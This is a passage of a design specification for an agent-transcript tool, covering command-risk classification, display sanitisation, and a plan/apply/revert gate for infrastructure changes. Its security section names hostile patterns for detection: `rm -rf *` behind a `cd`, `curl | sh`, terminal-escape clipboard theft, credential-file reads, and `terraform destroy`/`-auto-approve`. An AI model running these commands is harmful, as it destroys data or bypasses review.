  pendingPartial: number; // conservation: consumed+ignoredKnown+unknown+malformed+pendingPartial === lines
  adoptedParents: number;
  oversizedEnvelopeOnly: number;
  droppedByType: Record<string, number>;
  unknownByType: Record<string, number>;
}

export type FoldEvent =
  | { t: 'session'; session: SessionFact }
  | { t: 'turn'; turn: TurnFact } // upsert by id; carries active <-> abandoned flips
  | { t: 'item'; item: TurnItemFact } // upsert by ref.itemId
  | { t: 'diag'; diag: FoldDiagnostics };

export interface Fold<S> {
  init(): S;
  push(state: S, line: string, pos: { offset: number; length: number }): FoldEvent[];
  snapshot(state: S): string;
  restore(json: string): S;
}
```

#### B. Pure Views (`@nathanmauro/agentlog-core` — `view.ts`, `shell.ts`, `sanitize.ts`, `uri.ts`)

```ts
export type WhatItIsSource = 'agent_claim' | 'commentary' | 'grammar' | 'none';
export type CommandRisk = 'read' | 'mutating' | 'destructive' | 'unknown';
export type CommandStateLabel =
  | 'awaiting_approval'
  | 'running'
  | 'ok'
  | 'failed'
  | 'denied'
  | 'interrupted'
  | 'background'
  | 'unresolved'; // what a reader takes a label it does not know for

// As built, and as published. Flat on purpose: a row in another language needs no join.
export interface CommandView {
  id: string; // the item id: `=<id>` names this command exactly
  turnId: string;
  sessionUri: SessionUri; // the session that ran it; a row's index counts in this session
  liveness: Liveness;
  atMs: number | null; // null when the harness does not say
  durationMs: number | null;
  command: string; // raw runnable command — ALWAYS what copyCommand copies
  label: string; // 1-line compact display (leading cd stripped)
  program: string; // binary past sudo/env/cd/timeout/guards
  subcommand: string | null;
  cwd: string | null;
  effectiveCwd: string | null; // stripped leading `cd <dir>` resolved against fact.cwd
  chainedSegments: number; // >1 or $() appends "(+N chained)" to label/whatItIs
  hasSubstitution: boolean;
  whatItIs: { text: string; source: WhatItIsSource }; // display-only; NEVER drives safety
  risk: CommandRisk; // conservative; 'unknown' treated as destructive
  riskReasons: RiskReason[]; // e.g. ['imperative_infra_mutation']
  state: CommandPhase;
  // `state` as one word for a badge: the phase, except that a settled command shows its
  // outcome, or `background` when it ran in the background.
  stateLabel: CommandStateLabel;
  exitCode: number | null;
  note: string;
  output: OutputFact;
}

export interface OutputText {
  stdout?: string;
  stderr?: string;
  merged?: string;
}

// As built. Every string is well-formed Unicode: a preview is never cut inside a surrogate
// pair, and the unit counts are of the text as sent.
export interface OutputView {
  preview: string;
  stdoutPreview?: string;
  stderrPreview?: string;
  shownUnits: number;
  totalUnits: number | null;
  complete: boolean; // true ONLY when sourceComplete && !truncatedByPreview
  truncatedByPreview: boolean;
  sourceComplete: boolean;
  fullHandle?: BlobHandle; // read with `output`: session, `=<itemId>`, stream
}

export interface HookCommandInput {
  sessionUri: SessionUri;
  turnId: string;
  itemId: string;
  atMs: number;
  toolName: string;
  rawInput: unknown;
  rawOutput?: unknown;
  commentary?: string;
}

export declare function describeCommand(fact: CommandFact, commentary?: string): CommandView;
export declare function projectOutput(
  fact: OutputFact,
  text: OutputText,
  opts?: { preset?: 'row' | 'detail'; budgetUnits?: number; stripEscapes?: boolean }
): OutputView;
export declare function riskOf(command: string): CommandRisk;
export declare function normalizeHookCommand(input: HookCommandInput): {
  fact: CommandFact;
  view: CommandView;
  output: OutputView;
};
export declare function sanitizeDisplayText(text: string): string;
export declare function redactForEgress(text: string): { text: string; redactions: number };
```

#### C. Capability & Action Layer (`@nathanmauro/agentlog-core` `actions.ts` + `@nathanmauro/agentlog-node` `authority/`)

As built. Every shape here that crosses a process boundary is in the published contract
(§3.3.2) under the same name.

```ts
export type RuntimeCap =
  | 'commands'
  | 'full_output'
  | 'last_answer'
  | 'diff'
  | 'focus'
  | 'send'
  | 'interrupt'
  | 'approve'
  | 'resume'
  | 'fork'
  | 'infra_plan'
  | 'infra_apply'
  | 'infra_revert'
  | 'infra_drift';

export type SurfaceCap =
  | 'clipboard'
  | 'blob_fetch'
  | 'open_editor'
  | 'diff_view'
  | 'pane_focus'
  | 'share_url'
  | 'voice_tts';

export type ActionId =
  | 'copyCommand'
  | 'copyOutput'
  | 'copyOutputRaw'
  | 'explain'
  | 'open'
  | 'diff'
  | 'resume'
  | 'fork'
  | 'shareLink'
  | 'lastAnswer'
  | 'focus'
  | 'send'
  | 'interrupt'
  | 'approve'
  | 'infraPlan'
  | 'infraApply'
  | 'infraRevert'
  | 'infraDrift';

export type Op =
  | { op: 'send'; text: string }
  | { op: 'interrupt' }
  | { op: 'approve'; optionId: string; approvalItemId: string; promptHash: string }
  | { op: 'resume' }
  | { op: 'fork'; fromTurnId?: string }
  | { op: 'diff' }
  // One home per fact: the stack is on the target, the hash and revision are on the op.
  // Provider and spec path never cross the wire (§3.6.1).
  // `targetRevision` on a plan: plan the spec that revision recorded, as a
  // revert to it would, and leave the working spec alone.
  | { op: 'infra_plan'; targetRevision?: number }
  | { op: 'infra_apply'; planHash: string }
  // No hash on a revert: the confirm token is what binds the second step to the plan shown,
  // so the same ref is sent before and after.
  | { op: 'infra_revert'; targetRevision: number }
  | { op: 'infra_drift' };

// Every union is tagged. A reader never infers a member from which properties are present.
export type InvokeTarget =
  | { kind: 'slot'; slot: SlotUri; expectSession: SessionUri; epoch: number } // send, interrupt, approve
  | { kind: 'session'; session: SessionUri } // diff, resume, fork
  | { kind: 'stack'; stack: string }; // a registered stack id, never a path

// What an action is about, for display and grouping. No gate reads it.
export type ActionSubject =
  | { kind: 'item'; ref: ItemRef }
  | { kind: 'session'; uri: SessionUri }
  | { kind: 'stack'; uri: StackUri }; // `infra://stack/<id>`

// Wire-safe invocation reference. Nothing in it is trusted beyond naming what the caller
// wants (C2). One a server issued round-trips verbatim: a caller adds `confirmToken` and
// nothing else. `target` and `op` are the whole of one a caller writes itself.
export interface ActionRef {
  actionId?: ActionId; // display; when present it must be the op's action
  subject?: ActionSubject; // display
  target: InvokeTarget;
  op: Op;
  // The target's state the caller saw. A mutating op on a stack is refused without it.
  stateVersion?: number;
  argsHash?: string; // display tag only; the authority never compares it
  // Set by the surface that issued the ref, never by a caller: a digest of the rest of the
  // ref. One that carries it must come back equal as a JSON value, `confirmToken` apart.
  seal?: string;
  confirmToken?: string; // server-issued, single-use, bound to the plan that was shown
}

export type ActionEffect =
  | {
      kind: 'copy';
      inline: string;
      fullHandle?: BlobHandle;
      complete: boolean;
      rawAvailable: boolean;
    }
  | { kind: 'open_location'; path: string; line?: number }
  | { kind: 'navigate'; target: SessionUri | SlotUri; fallbackCopyText: string }
  | { kind: 'present_text'; title: string; text: string; spokenText?: string }
  // argv[], NEVER a shell string. Absent when the surface has no command line for it.
  | { kind: 'invoke'; ref: ActionRef; cliArgv?: string[] };

export interface Safety {
  readOnly: boolean;
  destructive: boolean;
  idempotent: boolean;
  requiresConfirmation: boolean;
  sideEffect: 'none' | 'clipboard' | 'navigation' | 'session_write' | 'process_exec';
}

export type RefusalCode =
  | 'no_binding'
  | 'stale_binding'
  | 'owned_elsewhere'
  | 'prompt_open'
  | 'composer_dirty'
  | 'needs_confirmation'
  | 'unsupported'
  | 'no_output'
  | 'missing_surface_cap'
  | 'stale_state' // another apply landed since the ref was made
  | 'plan_drifted' // a fresh plan no longer matches the bound planHash
  | 'spec_dirty' // a revert would overwrite spec edits no revision holds
  | 'plan_failed' // the provider could not plan; nothing changed
  | 'cancelled' // the caller went away before anything was claimed
  | 'imperative_infra_mutation';
// A reader that meets a code it does not know carries it as it came (`x-agentic-unknown`
// is null): it acts on `outcome` and shows the code.

export interface ActionDescriptor {
  id: ActionId;
  label: string;
  subject: ActionSubject;
  availability: { ok: true } | { ok: false; reason: RefusalCode };
  effect: ActionEffect;
  // safetyOf(effect), stated so a caller in another language does not need the table.
  // For display: the authority recomputes it and never reads this.
  safety: Safety;
}

export type Receipt = SendReceipt | InfraReceipt; // tagged by `kind`

export interface SendReceipt {
  kind: 'send';
  status: 'delivered' | 'queued' | 'unconfirmed';
  prompt?: ItemRef; // with `delivered`
  sendId?: string; // with `unconfirmed`
}

// Proof that the authority claimed ledger sequence `seq` and ran the provider.
export interface InfraReceipt {
  kind: 'infra';
  stack: string;
  seq: number;
  op: 'infra_apply' | 'infra_revert';
  planHash: string;
  status: 'applied' | 'failed'; // what the ledger recorded for `seq`
}

export type ExecuteData = InfraPlanArtifact | InfraDriftReport; // tagged by `kind`

// `outcome` is the whole classification. `reason` explains it and may gain values, so a
// caller branches on `outcome` and only displays or matches `reason`. A receipt is present
// exactly when something was claimed.
export type ExecuteResult =
  // The op ran. A read, or an apply that found nothing to change, has no receipt.
  // `actions`: what the surface that answered offers next, as refs to send back verbatim.
  | {
      outcome: 'done';
      receipt?: Receipt;
      data?: ExecuteData;
      dataOmitted?: boolean;
      actions?: ActionDescriptor[];
    }
  // Nothing was claimed and nothing ran. Never a receipt.
  | {
      outcome: 'refused';
      reason: RefusalCode;
      detail?: string;
      confirmToken?: string; // present exactly when the refusal is a question
      // The plan this is about: the one the token is bound to, or with plan_drifted the
      // plan as it is now. Here even when `data` had to be left out.
      planHash?: string;
      data?: ExecuteData; // the plan as it is now, with needs_confirmation and plan_drifted
      dataOmitted?: boolean;
      actions?: ActionDescriptor[]; // the apply or revert here is the ref the token goes on
    }
  // Something was claimed and then went wrong. Some of it may have taken effect.
  | { outcome: 'failed'; reason: 'apply_failed'; receipt: Receipt; detail: string };

// The one table of ops: the action an op belongs to, its safety and the kind of `data` it
// returns. READ_ONLY_OPS, MUTATING_OPS, safetyOf() and the contract's `x-agentic.ops` are all
// read from it, so they cannot disagree.
export declare const OP_TABLE: Readonly<Record<Op['op'], OpSpec>>;
export declare function safetyOf(effect: ActionEffect): Safety; // never read from wire JSON

export declare function resolveCommandActions(
  session: SessionFact,
  command: CommandView,
  output: OutputView,
  caps: { surface: ReadonlySet<SurfaceCap>; runtime?: ReadonlySet<RuntimeCap> }
): ActionDescriptor[];

export declare function resolveSessionActions(
  session: SessionFact,
  opts: {
    binding?: Binding;
    attention?: Attention;
    lastAnswer?: string;
    surfaceLink?: string;
    stateVersion?: number;
    surface: ReadonlySet<SurfaceCap>;
    runtime?: ReadonlySet<RuntimeCap>;
  }
): ActionDescriptor[];

export declare function resolveInfraActions(
  plan: InfraPlanArtifact,
  opts?: { runtime?: ReadonlySet<RuntimeCap>; revertTo?: number }
): ActionDescriptor[];

// What can be done about a stack as its ledger stands: what a server puts in `actions`.
export declare function resolveStackActions(
  status: InfraStackStatus,
  opts?: {
    runtime?: ReadonlySet<RuntimeCap>;
    plan?: InfraPlanArtifact; // of the working spec; offered for apply when it changes something
    revert?: { targetRevision: number }; // default: back to revertTargetOf(status)
  }
): ActionDescriptor[];
export declare function revertTargetOf(status: InfraStackStatus): number | undefined;

// @nathanmauro/agentlog-node — what a surface does around the authority. Neither is authority: a ref
// they issue meets every gate when it comes back.
export declare function sealRef<T extends object>(ref: T): T & { readonly seal: string };
export declare function sealProblem(ref: unknown): string | null; // null: no seal, or it holds
export declare function stackStatusResult(status: StackStatus): InfraStatusResult;
export declare function withNextActions(
  authority: Pick<Authority, 'status'>,
  ref: ActionRef,
  result: ExecuteResult
): ExecuteResult;

// @nathanmauro/agentlog-node — the ONLY place execution authority lives
export interface Authority {
  execute(
    ref: ActionRef,
    opts?: { cancel?: AbortSignal; interrupt?: AbortSignal }
  ): Promise<ExecuteResult>;
  // ...status(), initStack() (§3.6.1)
}
```

### 3.5 Security & Trust Boundaries

1. **Server-Internal `BlobRef` vs Wire `BlobHandle` (C1):** Clients never see or supply filesystem
   paths. A browser or PWA sends `BlobHandle { sessionUri, itemId, part }`; `@nathanmauro/agentlog-node`'s
   `BlobStore` re-derives the internal `BlobRef` (`file` spillover or `jsonl_slice { path,
lineOffset, lineLength, rowUuid, jsonPointer, fingerprint }`) from its own fold, canonicalizes
   via `fs.realpathSync`, verifies strict containment inside registered transcript roots (blocking
   `~/.codex/auth.json` and `tool-results/` symlinks), and checks `rowUuid` before returning text
   (rescanning on mismatch or returning `{ ok: false, reason: 'gone' }`).
2. **Mandatory Escape & Bidi Sanitizer (H2):** `sanitizeDisplayText()` strips C0 controls (except
   `\n` and `\t`), C1 controls (`0x80–0x9F`), CSI/OSC/ESC sequences (blocking `ESC[201~`
   bracketed-paste breakout injection, OSC 52 clipboard theft, and OSC 8 fake hyperlinks), and
   Unicode bidi overrides (`U+202A–202E`, `U+2066–2069`, `U+200E`, `U+200F`, `U+061C`). Runs by
   default on every `copy.inline` and human-readable CLI output; verbatim bytes require explicit
   `copyRawOutput` / `--raw`. Styled ANSI output is emitted as structured segments, never HTML.
3. **Verbatim Local Copy vs Egress-Only Redaction (M5):** Transcript facts and local clipboard
   copies remain verbatim on secrets so engineers can paste commands/tokens locally. Crossing an
   external trust boundary (`shareLink`, exports, Slack, push notifications, `spokenText` read
   aloud) runs `redactForEgress()` by default and records `redaction: 'applied'`.
4. **Root-Confined `open_location` (H7):** Editor opens resolve `fs.realpathSync`, assert prefix
   containment within the worktree root captured at session start, allow regular files only (never
   LaunchServices `open` on `.command`/`.inetloc`), and pass `--` before the path in editor `argv`
   (defeating `--extensions-dir=...` flag injection).
5. **Display-Only `whatItIs` vs Conservative `riskOf` (§2.3):** `whatItIs` is display-only—87.8% of
   Claude descriptions are model-authored (`source: 'agent_claim'`) and attacker-steerable under
   prompt injection. `copyCommand` ALWAYS copies raw `command` (never `label`); stripped leading
   `cd` surfaces as `effectiveCwd` so `cd /tmp/x && rm -rf *` never appears scoped to the repo
   root; chained commands (`&&`, `;`, `|`, `$(...)`) append `(+N chained)`. `riskOf(command)` is a
   separate linear-time conservative classifier (capped at 8 KiB) where any unparsed construct,
   command substitution, shell pipe (`curl | sh`), heredoc body, or dotfile/absolute redirect maps
   to `'destructive'` or `'unknown'` (treated as destructive).
6. **Zero Trust in Wire Safety Flags (C2):** `ActionEffect` carries no mutable `safety` booleans
   and no interpolated shell `cliFallback` strings (only `cliArgv: string[]`). `@nathanmauro/agentlog-node`
   recomputes `safetyOf(effect)` and verifies `stateVersion`, `approvalItemId`, `promptHash`,
   `planHash`, and `argsHash` atomically inside `execute()`.

### 3.6 Infrastructure-as-Code Operations (Invariant #13: Never Willy-Nilly)

> _"That's just like a core thing that I think people should do, they shouldn't just let their
> agent just do everything willy-nilly."_ — Nathan (voice direction, 2026-11-25, `t1tv`)

Agents MUST NOT mutate infrastructure imperatively. Every infrastructure change—cloud budgets, API
enablement, datasets, DNS records, `launchd` services, and listening ports—goes through declarative
desired-state specs with first-class **plan, apply, revert, and drift** operations:

| ActionId          | `Op`                 | Safety (`safetyOf`)                                                  | Contract & Guardrail                                                                                                                                                                                                                                                                                |
| :---------------- | :------------------- | :------------------------------------------------------------------- | :-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **`infraPlan`**   | `op: 'infra_plan'`   | `readOnly: true`, `idempotent: true`, `sideEffect: 'process_exec'`   | Diffs declarative desired spec against observed live state. Emits `InfraPlanArtifact` (`provider`, `stack`, `specPath`, `planHash`, `stateVersion`, `summary: { add, change, destroy }`, `changes`, `reversible`, `irreversible`).                                                                  |
| **`infraApply`**  | `op: 'infra_apply'`  | `readOnly: false`, `destructive: true`, `requiresConfirmation: true` | **Fail-closed:** `ActionRef` binds exact `planHash` + `stateVersion` (plus server-issued one-time `confirmToken`). If live state or the spec changed since planning, `@nathanmauro/agentlog-node` refuses with `plan_drifted` / `stale_state` rather than applying a surprise diff.                          |
| **`infraRevert`** | `op: 'infra_revert'` | `readOnly: false`, `destructive: true`, `requiresConfirmation: true` | First-class undo: converge live state to the spec of ledger revision N. Step 1 plans that spec and returns the plan plus a `confirmToken`, leaving the working spec as it was; step 2 restores it and applies it through the same gates as `infraApply`. A revert is itself a new forward revision. |
| **`infraDrift`**  | `op: 'infra_drift'`  | `readOnly: true`, `idempotent: true`                                 | Compares declared desired spec against live observed state and surfaces out-of-band or imperative drift before the next plan/apply.                                                                                                                                                                 |

#### 3.6.1 The Authority Gate Pipeline (as built, slices 1 and 2)

`execute(ActionRef)` in `@nathanmauro/agentlog-node` (`src/authority/execute.ts`) is the one place a
mutation can happen. It is implemented for the four infra ops; session ops (`send`, `approve`,
`resume`, ...) refuse `unsupported` until their own slices. Every mutating op runs the same
gates, in this order:

| Gate | Check                                                                                                                                                              | Refusal                                |
| :--- | :----------------------------------------------------------------------------------------------------------------------------------------------------------------- | :------------------------------------- |
| G1   | The stack is registered server-side (`ae infra init`). The wire names a stack id, never a provider or path.                                                        | `unsupported`                          |
| G2   | No other writer is mid-apply: not this process, not another, not a provider that outlived its writer. A sequence left `in_doubt` gets an `unknown` outcome first.  | `owned_elsewhere`                      |
| G3   | `ref.stateVersion` equals the sequence of the last ledger intent (not the last success: failed and crashed applies move live state too).                           | `stale_state`                          |
| G4   | A presented `confirmToken` is spent (unlinked) before anything else, whatever happens next. What it was minted for is compared at G6, against the fresh plan.      | (falls to G5)                          |
| G5   | Plan again, with the spec digest read before and after the provider runs. The fresh `planHash` must equal the one in the op. A stored plan file is never trusted.  | `plan_drifted` + the plan as it is now |
| G6   | An empty plan returns `ok` and leaves no ledger record. Without a valid token for exactly this (stack, op kind, planHash, stateVersion, targetRevision), mint one. | `needs_confirmation` + `confirmToken`  |
| X    | The last moment a cancel counts. A caller that went away while the plan ran gets no intent written in its name.                                                    | `cancelled`                            |
| C    | Snapshot the spec, then create `ledger/<seq>.intent.json` exclusively.                                                                                             | `stale_state`                          |
| A    | `provider.apply(handle)`: exactly the planned change set, or fail.                                                                                                 | `apply_failed` + receipt               |
| O    | Create `ledger/<seq>.outcome.json` (`applied` or `failed`).                                                                                                        |                                        |

- **The claim (C) is the point of no return.** `execute(ref, { cancel, interrupt })` takes two
  signals, and they mean different things because the two halves of the pipeline do. Before the
  claim nothing has happened, so `cancel` is honoured at every step: it stops a plan in progress
  (a plan changes nothing, so it is interrupted and then killed), and the request is refused
  `cancelled` with no ledger record. A cancel that arrives before the request starts does not
  spend the confirm token; one that arrives during the re-plan does, because G4 already ran.
  After the claim `cancel` is ignored: the authority owes the ledger an outcome. `interrupt`
  is the only thing that reaches a running apply. It sends the provider one SIGINT and then
  waits, however long that takes, and never escalates to a kill. The result is `apply_failed`
  with a receipt and an outcome of `failed` plus `interrupted: true`; whatever had changed
  stays changed. Stopping is first safe, then honest, and never fast.
- **One lane per stack, per process.** Everything that runs the provider on a stack goes through
  one queue in arrival order, so two requests never plan in one working directory at once.
  Reads (plan, drift) wait their turn. A second mutation does not wait: it would only queue to
  be told its state version is stale, so it is refused `owned_elsewhere` at once, before it
  plans or spends a token. `status()` takes no lane and runs no provider.
- **Providers run isolated** (`src/infra/run.ts`). The binary gets its own session and process
  group, so a Ctrl-C or hangup aimed at the caller's group never reaches it by accident. Its
  stdout and stderr go to 0600 files, not pipes: a child writing to a pipe dies of SIGPIPE when
  its reader is killed, which would turn "the writer died" into "the apply died halfway". The
  call resolves only when the child has exited. A Terraform apply therefore survives a
  SIGKILLed `ae` and finishes on its own, state lock released.
- **A provider can outlive its writer, so its pid is in the ledger too.** As soon as the apply's
  process exists, `ledger/<seq>.child.json` records its pid and start time. The head of a stack
  is one of:

  | Head          | Meaning                                                                                                                  |
  | :------------ | :----------------------------------------------------------------------------------------------------------------------- |
  | `none`        | No revision yet.                                                                                                         |
  | `applied`     | The last sequence has an `applied` outcome.                                                                              |
  | `failed`      | The last sequence has a `failed` outcome. Some resources may have changed.                                               |
  | `in_progress` | No outcome, and the writer or the provider it started is alive (pid and start time both match). Mutations are refused.   |
  | `in_doubt`    | No outcome, and both are gone. Live state is the truth; the ledger does not know it.                                     |
  | `unknown`     | A later mutator found the sequence `in_doubt` and recorded that before doing anything else. Reads never write a verdict. |

  A pid alone proves nothing after a reboot or a wrap, so liveness is pid plus the start time
  `ps` reports; with no start time on record, a live pid counts as alive, because refusing a
  second writer is the safe mistake.

- **The intent says who asked.** It carries `origin { surface, ppid }` (`cli`, `serve-stdio`,
  or an embedder's name, plus the process that spawned it) and `confirm { mintedAtMs,
consumedAtMs }`. No gate reads either. They are for the audit: a confirmation consumed a
  millisecond after it was minted was not read by a person, and this is where that shows.
- **Ledger records are durable before they count.** Each is written to a temp file, fsynced,
  hard-linked into place (exclusive and atomic at once), and the directory is fsynced after.

- **`planHash`** is an HMAC-SHA256, under a per-stack 0600 key, of `{provider, stack,
specDigest, changes[{address, fingerprint}]}`. Both halves are needed. The spec digest
  (length-prefixed path and bytes of every spec file) sees edits that produce no resource diff
  yet. The change fingerprints (sha256 of each unredacted change, `before` state and unknown
  markers included) see live state and `TF_VAR_*` moving under an unchanged spec. Real secret
  values are hashed, never displayed; the HMAC keeps the hash from being a guessing oracle.
- **The exclusively created intent record is the lock, the write-ahead log and the version bump
  in one.** There is no lock file and no timeout. An intent with no outcome whose writer and
  provider are both gone is `in_doubt`; old refs are already stale, and the next plan diffs
  against live state, so it is true by construction.
- **What the confirm token proves:** that what was confirmed is what runs. It does not prove a
  human was present; that is the surface's job. There is no `--yes` and no `-auto-approve`.
- **Revert means "converge to the spec of revision N", not "undo apply N+1":** out-of-band
  changes make an inverse delta unknowable. The spec of every revision is snapshotted
  (content-addressed) into the intent before the apply runs. A revert hands revision N's
  files to the provider, which plans them apart from the working tree (`plan(specRoot,
cancel, spec)`; Terraform plans a scratch copy of the root whose non-spec entries are
  symlinks back into it, and the saved plan still applies from the root). The working tree is
  written once, by a revert that has claimed its sequence, just before its apply. It refuses
  `spec_dirty` unless some revision holds the working spec, checked before the plan and again
  just before the claim, so an edit made while the revert planned is never overwritten. A
  refusal therefore changes nothing, which is what the contract says a refusal is, and a
  declined revert needs no backing out. The authority never makes a git commit: after a
  confirmed revert the restored spec shows up as a working-tree diff for its owner to commit.
  There is
  no spec before revision 1, so `targetRevision: 0` is `unsupported`; destroy is a separate
  future op. The second step is the first ref again with the token: the token is bound to
  (stack, revert, planHash, stateVersion, targetRevision), so the op names no hash, and a
  plan that moved in between is shown and asked about again, never run.
- **A plan of revision N (`infra_plan` with `targetRevision`)** plans the same way, apart
  from the working tree, and never claims anything. It is a read: any number of processes can
  run it at once, a kill in the middle leaves nothing behind, and a dirty working spec does
  not stop it. It is how a revert is reviewed without asking for one. A read-only server
  carries it.
- **`reversible`** is spec-reversible only: a prior revision exists and no change deletes or
  replaces. It is a warning on the confirmation, with the offending addresses in
  `irreversible`; it says nothing about data a deleted resource held.
- **Drift vs pending:** a non-empty plan is `drifted` only when the working spec is the one
  last applied. Otherwise it is `pending`, the owner's own unapplied edit.
- **`InfraProvider` seam** (`src/infra/provider.ts`): `specFiles`, `plan(specRoot, cancel)`,
  `apply(handle, { interrupt, onChild })`, `discard`, optional `init`. Drift and revert are not provider verbs; the authority composes
  them from `plan`, `apply` and the ledger, so no provider can define undo as teardown. The
  Terraform/OpenTofu provider drives saved plan files (`plan -out`, `show -json`,
  `apply <planfile>`) with `TF_CLI_ARGS*` and `TF_WORKSPACE` stripped. Its spec allowlist is
  `*.tf`, `*.tf.json`, `*.tfvars[.json]` and `.terraform.lock.hcl`; state files and
  `.terraform/` are never snapshotted or restored.
- **State on disk:** `$AGENTIC_STATE_DIR` (default `~/.agentic/state`) `/infra/<stack>/`
  holds `stack.json`, `hmac.key`, `confirm/` (one file per outstanding token, named by its
  hash; expired ones are pruned and at most 32 are kept), `blobs/` and
  `ledger/` (`<seq>.intent.json`, `<seq>.child.json`, `<seq>.outcome.json`, sequence
  zero-padded to six digits).
- **Action descriptors** (`resolveInfraActions`) carry `cliArgv` of `['ae','infra',...]`, never
  a raw `terraform` or `cockpit-svc` argv: advertising the imperative bypass would contradict
  Invariant #13.

Known limits: liveness is judged on one host, so a state dir shared between machines (NFS, a
synced folder) is not supported; an interrupt asks once and then waits, so a provider that
ignores SIGINT holds the stack `in_progress` until someone ends it by hand; a revert killed
after its claim and before its apply leaves revision N's spec in the working tree (a spec its
own intent holds, and the head is `in_doubt`); an earlier spec that names its own absolute
path (`abspath(path.module)`, `path.cwd`) would plan the scratch copy, so the Terraform
provider finds that path in the plan and refuses `plan_failed` instead; two Terraform plans of
one stack at the same moment contend for its state lock, and the loser is refused
`plan_failed` (`-lock-timeout=0s`), which changes nothing; files a spec reads
through `file()`/`templatefile()` are outside the spec digest (their effect still shows in the
change fingerprints) and outside revert snapshots; a restored `.terraform.lock.hcl` that pins
different provider versions needs a fresh `ae infra init`; `cockpit-svc` has no provider yet
(its CLI has no plan verb).

**`riskOf()` Guardrails for Imperative Infrastructure Mutations:**
Because existing harnesses still run shell tools, `riskOf(command)` in `@nathanmauro/agentlog-core/shell.ts`
explicitly detects imperative infrastructure mutations and marks them `destructive` with reason
`imperative_infra_mutation`:

- Cloud CLI mutations: `gcloud services enable/disable`, `gcloud billing ...`, `bq mk/rm/update`,
  imperative DNS/IAM changes.
- Service/process mutations: `launchctl bootstrap/bootout/load/unload/kickstart`, unguarded
  background server launches.
- Unplanned IaC bypasses: `terraform apply -auto-approve`, `tofu apply -auto-approve`,
  `terraform destroy`, `tofu destroy`.

**`riskOf()` on the gated path.** `ae infra ...` is rated by the most the gate lets each verb
do, so a transcript that shows an agent using the lifecycle reads differently from one that
shows it going around:

| Command                                                  | Risk          | Why                                                          |
| -------------------------------------------------------- | ------------- | ------------------------------------------------------------ |
| `ae infra plan`, `drift`, `log`, `help`                  | `read`        | No infrastructure changes; `OP_TABLE` calls these read-only  |
| `ae infra init`                                          | `mutating`    | Registers a stack; the provider fetches plugins              |
| `ae infra apply` or `revert` without `--confirm`         | `mutating`    | Plans and mints a token: it arms the next command, no more   |
| `ae infra apply` or `revert` with `--confirm`            | `destructive` | Changes live state; reason `gated_infra_mutation`            |
| `ae sessions`, `commands`, `explain`, `doctor`, `schema` | `read`        |                                                              |
| `ae copy-cmd`, `copy-out`                                | `mutating`    | Writes the clipboard; `read` with `--stdout`                 |
| `ae serve` without `--allow`                             | `read`        | The server refuses every mutating op                         |
| `ae serve --allow ...`                                   | `unknown`     | What it runs depends on lines the command text does not show |
| any other `ae` verb                                      | `unknown`     | The table does not know it                                   |

A confirmed apply is `destructive`, the same level as `terraform apply -auto-approve`, because
it can delete resources and the token proves what was confirmed, not who confirmed it. The
reason is what tells the two apart: `gated_infra_mutation` for the lifecycle,
`imperative_infra_mutation` for the bypass. The infra rows are checked against `OP_TABLE`
(`packages/core/test/security-and-shell.test.mjs`): every `cliArgv` an infra descriptor
advertises is `read` exactly when its op is read-only, and never `unknown`. Being the gated
path excuses nothing else on the line: a substitution, a sensitive redirect, `sudo` or a
chained `rm` still decide the rating.

**First Two Concrete Production Cases:**

1. **GCP Lab (`t22n`, Terraform / OpenTofu):** Cloud billing budgets, API enablement (BigQuery,
   Cloud Billing Budget), per-query BigQuery quotas, datasets, and DNS records are declared in HCL
   and driven through the 4-verb lifecycle (`tofu plan -out=<planfile>` → `InfraPlanArtifact` →
   `planHash`-bound `tofu apply <planfile>` → ledger-revision restore + plan + apply for
   `infraRevert` → a fresh plan for `infraDrift`) instead of ad-hoc `gcloud` / `bq` commands.
2. **`cockpit-svc` Server Manager (`t226`, `launchd` + ports):** One desired-state JSON spec per
   service under `~/.config/cockpit/svc/`, reconciled via `reconcile(spec, observed)` with a
   deterministic port/Tailscale allocator and `launchd` ownership (`cockpit-svc up`, `down`, `ls`,
   `adopt`), reinforced by a `PreToolUse` hook (`scripts/cockpit-svc-guard`) steering agents away
   from ad-hoc background shell or `nohup` servers.

---

## §4. Adapter Contracts (3 Concrete Adapters)

### 4.1 Claude Code Transcript Adapter (`@nathanmauro/agentlog-node` + `@nathanmauro/agentlog-core/fold`)

- **Multi-root discovery (`locate.ts`):** Scans `~/.claude/projects/` and sibling
  `CLAUDE_CONFIG_DIR` roots (`~/.claude-*/projects/`, e.g. `~/.claude-stickdoctor`), resolving main
  `<sid>.jsonl`, `<sid>/tool-results/<id>.*`, `<sid>/subagents/agent-*.{jsonl,meta.json}`, and
  `<sid>/subagents/workflows/<runId>/agent-*.jsonl` into node-only `SourceRef[]`.
- **Byte-accurate incremental tailing (`tail.ts`):** Splits exclusively on raw byte `0x0A`
  (`Buffer.indexOf(0x0A)`) so multibyte UTF-8 never drifts byte offsets. Consumes only through the
  last `\n`, counting unterminated tails in `pendingPartial` and counting corrupt complete lines in
  `malformed` without stalling. Disposable cursors (`<= 64 KiB`) store
  `{ dev, ino, size, headHash, offset, foldVersion }`; if `size < offset` or `headHash` changes,
  refold cleanly from byte 0. Detect file change by `size`, never `mtime` (poisoned by async
  `ai-title` and `api-request-blob` appends).
- **Depth-aware offset-0 prefilter & oversized-line envelope (`envelope.ts`):** Fast-skips the
  45,000+ known telemetry bloat rows (`data-flow-records`, `api-request`, `api-request-blob`,
  `api-request-shape`) strictly by scanning top-level `"type"` at JSON depth 0—never substring
  matching (which would drop a `tool_result` grepping a transcript!). Lines `>256 KiB` (up to
  3.06 MB base64 images/blobs) are **never skipped structurally**: the envelope scanner extracts
  `uuid`, `parentUuid`, `logicalParentUuid`, `type`, `timestamp`, `message.id`, and tool IDs so the
  DAG remains intact, replaces large payload strings with server-internal `BlobRef`s, and increments
  `oversizedEnvelopeOnly`.
- **Sound turn-opener active-branch tracking (`claude.ts`):** Replaces unsound "later `user` row
  off-tip" rewind detection with exact turn-opener lineage:
  - **Turn-openers** are real human prompts (filtering `isMeta`, `isCompactSummary`,
    `tool_result`-only rows, `origin.kind === 'task-notification'`, `promptSource ∈ {system,sdk}`,
    and injected prefixes `<system-reminder>`, `<task-notification>`, `<local-command-*>`,
    `[Request interrupted`) plus `system(subtype: 'compact_boundary')`.
  - Fold state retains `rows: Map<uuid, turnIdx>`,
    `turns: Array<{ id, parentTurn, edge: 'chain' | 'logical' | 'adopted' }>`, `headTurn`,
    `openCalls: Map<toolUseId, itemId>`, `openUsage: Map<messageId, Usage>`, and `diag`.
